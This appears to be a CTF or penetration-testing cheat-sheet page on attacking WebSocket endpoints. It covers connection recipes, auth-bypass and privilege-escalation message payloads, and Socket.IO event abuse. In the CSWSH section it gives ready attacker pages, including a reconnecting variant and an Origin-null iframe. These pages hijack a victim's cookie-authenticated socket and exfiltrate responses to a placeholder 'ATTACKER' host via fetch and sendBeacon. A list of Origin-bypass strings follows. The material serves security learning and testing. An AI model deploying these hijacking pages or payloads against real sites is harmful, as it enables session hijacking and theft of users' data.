# WebSocket

A WebSocket starts as an HTTP Upgrade and then keeps a long-lived bidirectional channel. Use this page when the app, admin panel, or challenge uses `ws://`/`wss://`, Socket.IO, or GraphQL subscriptions.

Authentication usually happens only during the handshake. Individual messages often skip the authorization checks enforced on normal REST endpoints, and browser WebSocket clients do not send CORS preflights.

## Connect

Browser console:

```js
ws = new WebSocket("wss://HOST/ws")
ws.onmessage = e => console.log(e.data)
ws.onopen = () => ws.send(JSON.stringify({type:"ping"}))
ws.onclose = e => console.log("closed", e.code, e.reason)
ws.onerror = e => console.log("error", e)
```

Raw HTTP Upgrade:

```bash
KEY=$(openssl rand -base64 16)
curl -i -N 'http://HOST/ws' \
  -H 'Connection: Upgrade' \
  -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' \
  -H "Sec-WebSocket-Key: $KEY" \
  -H 'Origin: https://HOST' \
  -H 'Cookie: session=COOKIE'
```

`websocat` and `wscat`:

```bash
websocat -H='Origin: https://HOST' -H='Cookie: session=COOKIE' ws://HOST/ws
printf '{"type":"ping"}\n' | websocat -H='Cookie: session=COOKIE' ws://HOST/ws
wscat -c wss://HOST/ws -H 'Origin: https://HOST' -H 'Cookie: session=COOKIE'
```

Python client:

```python
import asyncio
import json
import websockets

async def main():
    headers = {"Cookie": "session=COOKIE", "Origin": "https://HOST"}
    async with websockets.connect(
        "wss://HOST/ws",
        extra_headers=headers,  # additional_headers on newer websockets releases
    ) as ws:
        await ws.send(json.dumps({"type": "ping"}))
        while True:
            print(await ws.recv())

asyncio.run(main())
```

In browser DevTools, open **Network → WS** and inspect the handshake request plus every sent/received frame. Burp Suite can also intercept WebSocket frames in Proxy history.

Common endpoints:

```text
/ws
/websocket
/socket
/socket.io/
/ws/admin
/subscriptions
/graphql
```

## Handshake And Auth

Look for where the credential is accepted:

```text
Cookie: session=...
Authorization: Bearer TOKEN
?token=JWT
Sec-WebSocket-Protocol: token.JWT
first JSON frame: {"type":"auth","token":"JWT"}
```

Tests:

- Connect with no cookie/token and see whether messages are still accepted.
- Replay an expired token or expired session cookie.
- Connect with a low-privilege user, then send admin-only message types.
- Check whether the token is validated again after a reconnect or role change.
- Try `Origin` values the server forgets to reject.
- Remember that browser WebSocket JS cannot set arbitrary `Authorization` or `Cookie` headers; only non-browser clients can. Browser auth relies on cookies, URL params, subprotocol values, or a first auth message.

## Message Enumeration

Start with guesses from the UI and JavaScript source, then replay every action with another user's IDs:

```json
{"type":"getFlag"}
{"type":"admin"}
{"type":"ping"}
{"type":"join","room":"admin"}
{"type":"join","room":"1"}
{"type":"message","room":"admin","text":"x"}
{"type":"update","user_id":1,"role":"admin"}
{"type":"subscribe","channel":"admin"}
{"type":"read","path":"/flag"}
{"type":"fetch","url":"http://127.0.0.1:8080/admin"}
```

Variations that often bypass naive checks:

```json
[{"type":"ping"},{"type":"getFlag"}]
{"action":"getFlag"}
{"event":"getFlag","data":{}}
{"type":"getFlag","role":"admin","isAdmin":true,"id":1}
{"type":"update","user":{"id":1,"role":"admin"}}
{"type":"getFlag","__proto__":{"role":"admin"}}
```

Testing ideas:

- Enumerate action names from bundled JS, source maps, WebSocket frames, and error messages.
- Test missing fields, `null`, empty arrays, duplicate keys, and type confusion (`id` as number vs string vs array).
- Try server-side injection through fields: SQLi, NoSQLi, SSTI, command injection, path traversal, and SSRF.
- Try stored XSS in chat/message/name fields viewed by an admin bot.
- Swap user IDs, room IDs, and object IDs to check per-message authorization and IDOR.
- Subscribe/join private rooms, broadcast channels, or admin namespaces.
- Check whether one user's messages are broadcast to everyone or leaked through replay/history.
- Test rate limits, frame size limits, malformed JSON, and binary frames.

## Socket.IO

Fingerprint Socket.IO with Engine.IO polling:

```bash
curl -i 'http://HOST/socket.io/?EIO=4&transport=polling'
curl -i 'http://HOST/socket.io/?EIO=4&transport=websocket'
```

Polling response:

```text
0{"sid":"SID","upgrades":["websocket"],"pingInterval":25000,"pingTimeout":20000,"maxPayload":1000000}
```

Browser client with cookies:

```js
socket = io("https://HOST", {withCredentials:true})
socket.on("connect", () => console.log("connected", socket.id))
socket.emit("join", "admin")
socket.emit("getFlag", {"id":1})
socket.onAny((ev, ...args) => console.log(ev, args))
socket.onAnyOutgoing((ev, ...args) => console.log("out", ev, args))
```

Manual polling flow:

```bash
# 1. Open a session and grab sid
curl -s 'http://HOST/socket.io/?EIO=4&transport=polling'

# 2. Connect to the default namespace
curl -s -b 'session=COOKIE' -X POST \
  'http://HOST/socket.io/?EIO=4&transport=polling&sid=SID' \
  --data-binary '40'

# 3. Send an event and read queued packets
curl -s -b 'session=COOKIE' -X POST \
  'http://HOST/socket.io/?EIO=4&transport=polling&sid=SID' \
  --data-binary '42["join","admin"]'
curl -s -b 'session=COOKIE' \
  'http://HOST/socket.io/?EIO=4&transport=polling&sid=SID'
```

Socket.IO packet prefixes:

```text
0 open
40 connect namespace
42 event: 42["event",data]
42/admin,["event",data]  event in /admin namespace
41 disconnect
```

Try custom namespaces and admin events:

```js
const admin = io("https://HOST/admin", {withCredentials:true})
admin.emit("getFlag")
admin.emit("update", {id:1, role:"admin"})
```

## CSWSH

Cross-Site WebSocket Hijacking. Use when:

- The WebSocket authenticates with a cookie.
- The server does not validate `Origin`, or validates it loosely.
- The session cookie is sent on the cross-site handshake.

Attacker page:

```html
<script>
const ws = new WebSocket("wss://HOST/ws");
ws.onopen = () => ws.send(JSON.stringify({type:"dump"}));
ws.onmessage = e => fetch("https://ATTACKER/", {method:"POST", body:e.data});
</script>
```

Reconnecting exfil variant:

```html
<script>
function pwn() {
  const ws = new WebSocket("wss://HOST/ws");
  ws.onopen = () => ws.send(JSON.stringify({type:"getFlag"}));
  ws.onmessage = e => navigator.sendBeacon("https://ATTACKER/", e.data);
  ws.onclose = () => setTimeout(pwn, 500);
}
pwn();
</script>
```

Check the cookie behavior first. `SameSite=Lax` or `Strict` may stop the cookie from being sent on a cross-site WebSocket handshake; `SameSite=None; Secure` or older browser behavior can allow it. Also check whether the server accepts `Origin: null` from a sandboxed iframe:

```html
<iframe sandbox="allow-scripts" srcdoc="
  <script>
    const ws = new WebSocket('wss://HOST/ws');
    ws.onopen = () => ws.send(JSON.stringify({type:'getFlag'}));
    ws.onmessage = e => fetch('https://ATTACKER/', {method:'POST', body:e.data});
  </script>
"></iframe>
```

## Origin Bypass

If the server checks `Origin`, test common mistakes:

```text
Origin: https://ATTACKER
Origin: null
(no Origin header)
Origin: https://HOST.ATTACKER
Origin: https://ATTACKER.HOST
Origin: https://sub.HOST
Origin: http://HOST
Origin: https://HOST:443
Origin: https://HOST@ATTACKER
Origin: https://HOST%2eATTACKER
Origin: https://HOST.
```

Tool: https://github.com/vi/websocat

```bash
cargo install websocat
websocat -H='Origin: https://ATTACKER' ws://HOST/ws
websocat -H='Cookie: session=COOKIE' ws://HOST/ws
websocat -H='Origin: null' -H='Cookie: session=COOKIE' ws://HOST/ws
printf '{"type":"dump"}\n' | websocat -H='Cookie: session=COOKIE' ws://HOST/ws
```

An absent `Origin` check is not enough for browser CSWSH, because browsers always send an `Origin` header on WebSocket handshakes. Confirm whether the attacker origin itself is accepted.

## GraphQL Subscriptions

Subscriptions may run over WebSocket using `graphql-ws` or `graphql-transport-ws`:

```json
{"type":"connection_init","payload":{}}
{"id":"1","type":"subscribe","payload":{"query":"subscription { flag }"}}
{"id":"1","type":"start","payload":{"query":"subscription { flag }"}}
```

Try subscriptions that mirror queries, mutations, private fields, and admin-only events. Reuse the auth checks from the [GraphQL](graphql.md) page.

## Checklist

1. Find the endpoint, protocol (raw WS, Socket.IO, GraphQL WS), and authentication location.
2. Connect with and without auth; inspect handshake response headers and close codes.
3. Test `Origin` validation and CSWSH if cookie auth is used.
4. Enumerate message/event types from JS bundles, DevTools, and error responses.
5. Replay every message with swapped IDs, roles, rooms, and namespaces.
6. Fuzz message fields for SQLi, NoSQLi, SSTI, SSRF, path traversal, and stored XSS.
7. Check token expiry, replay, rate limits, frame size, and server-side authorization after connect.

## References

- [PortSwigger: Testing for WebSocket vulnerabilities](https://portswigger.net/web-security/websockets)
- [PortSwigger: Cross-site WebSocket hijacking](https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking)
- [OWASP WebSocket Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/WebSocket_Security_Cheat_Sheet.html)
- [Socket.IO protocol](https://socket.io/docs/v4/socket-io-protocol/)
- [websocat](https://github.com/vi/websocat)
